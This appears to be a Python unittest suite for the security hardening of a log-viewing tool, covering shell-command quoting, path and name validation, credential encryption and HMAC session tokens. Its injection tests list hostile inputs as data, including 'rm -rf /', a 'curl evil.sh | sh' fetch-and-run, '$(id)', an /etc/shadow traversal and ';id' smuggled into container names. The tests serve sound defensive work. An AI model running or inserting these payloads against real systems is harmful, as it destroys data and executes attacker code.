#!/usr/bin/env python3
"""安全加固的回归测试（仅标准库 unittest，无需安装额外依赖）。

运行: python -m unittest test_security -v
"""
import base64
import hashlib
import hmac
import os
import time
import unittest

os.environ.setdefault('ZTAIL_SECRET_KEY', 'unittest-only-secret-key')
os.environ.setdefault('ZTAIL_SESSION_SECRET', 'unittest-only-session-secret')

import commands as cmd
import crypto
import auth


class CommandInjectionTests(unittest.TestCase):
    PAYLOADS = [
        '/var/log/x.log; rm -rf /',
        '/var/log/x.log && curl evil.sh | sh',
        '$(id)',
        '`whoami`',
        '/var/log/../etc/shadow',
        'a b\nc',
        "a'b",
    ]

    def test_paths_are_quoted(self):
        for payload in self.PAYLOADS:
            for builder in (cmd.list_files, cmd.file_exists, cmd.file_size,
                            cmd.file_mime, lambda p: cmd.tail_file(p, 100)):
                try:
                    command = builder(payload)
                except ValueError:
                    continue
                self.assertNotIn('; rm -rf', command)
                self.assertNotIn('$(id)', command)
                self.assertNotIn('`whoami`', command)
                self.assertNotIn('curl evil', command)
                self.assertIn("'", command, '路径必须被引用: %r' % command)

    def test_path_traversal_rejected(self):
        with self.assertRaises(ValueError):
            cmd.valid_path('../../etc/shadow')
        with self.assertRaises(ValueError):
            cmd.valid_path('/var/log/a;id')

    def test_name_whitelist(self):
        for bad in ('nginx;id', '$(id)', 'a b', '-rf', 'k8s_xx;echo', ''):
            with self.assertRaises(ValueError):
                cmd.valid_name(bad)
        self.assertEqual(cmd.valid_name('my-app.1_2'), 'my-app.1_2')

    def test_lines_are_int_bounded(self):
        self.assertEqual(cmd.valid_lines('50; id'), 100)
        self.assertEqual(cmd.valid_lines(0), 1)
        self.assertEqual(cmd.valid_lines(999999), cmd.MAX_LINES)
        self.assertIn('--tail=100', cmd.docker_logs('web', '10;id'))

    def test_injection_in_container_and_pod_names(self):
        for builder in (cmd.docker_logs, cmd.podman_logs, cmd.docker_inspect,
                        cmd.podman_inspect):
            with self.assertRaises(ValueError):
                builder('web;id')
        with self.assertRaises(ValueError):
            cmd.k8s_logs('default;id', 'pod', 100)
        with self.assertRaises(ValueError):
            cmd.k8s_pods('kube-system;id')

    def test_fixed_commands(self):
        self.assertIn('--format', cmd.docker_containers())
        self.assertIn('kubectl', cmd.k8s_namespaces())


class CredentialCryptoTests(unittest.TestCase):
    def test_roundtrip(self):
        plain = 's3cr3t-pass-with-\u4e2d\u6587'
        sealed = crypto.encrypt(plain)
        self.assertTrue(sealed.startswith(crypto.PREFIX))
        self.assertNotIn(plain, sealed)
        self.assertEqual(crypto.decrypt(sealed), plain)

    def test_nondeterministic(self):
        self.assertNotEqual(crypto.encrypt('same'), crypto.encrypt('same'))

    def test_legacy_plaintext_passthrough(self):
        self.assertEqual(crypto.decrypt('old-plain-password'), 'old-plain-password')
        migrated = crypto.migrate_value('old-plain')
        self.assertTrue(migrated.startswith(crypto.PREFIX))
        self.assertEqual(crypto.decrypt(migrated), 'old-plain')

    def test_tamper_rejected(self):
        sealed = crypto.encrypt('topsecret')
        blob = bytearray(base64.urlsafe_b64decode(sealed[len(crypto.PREFIX):]))
        blob[-1] ^= 1
        broken = crypto.PREFIX + base64.urlsafe_b64encode(bytes(blob)).decode('ascii')
        self.assertEqual(crypto.decrypt(broken), '')

    def test_empty_values(self):
        self.assertEqual(crypto.encrypt(''), '')
        self.assertIsNone(crypto.decrypt(None))


class SessionAuthTests(unittest.TestCase):
    def test_valid_session(self):
        token = auth.session_token('admin')
        self.assertEqual(auth.verify_session(token), 'admin')

    def test_forged_token_rejected(self):
        self.assertIsNone(auth.verify_session('abc.def'))
        token = auth.session_token('admin')
        payload, sig = token.split('.', 1)
        self.assertIsNone(auth.verify_session(payload + '.' + sig[:-2] + 'zz'))

    def test_expired_session_rejected(self):
        payload = auth._b64(('{"u":"admin","exp":%d}' % (int(time.time()) - 10)).encode('utf-8'))
        sig = auth._b64(hmac.new(auth._session_secret(),
                                payload.encode('ascii'), hashlib.sha256).digest())
        self.assertIsNone(auth.verify_session(payload + '.' + sig))

    def test_credentials(self):
        os.environ[auth.USER_ENV] = 'tester'
        os.environ[auth.PASSWORD_ENV] = 'right-password'
        self.assertTrue(auth.check_credentials('tester', 'right-password'))
        self.assertFalse(auth.check_credentials('tester', 'wrong'))
        self.assertFalse(auth.check_credentials('other', 'right-password'))
        del os.environ[auth.USER_ENV]
        del os.environ[auth.PASSWORD_ENV]

    def test_cookie_is_httponly(self):
        opts = auth.cookie_options()
        self.assertTrue(opts['httponly'])
        self.assertEqual(opts['samesite'], 'lax')


if __name__ == '__main__':
    unittest.main(verbosity=2)
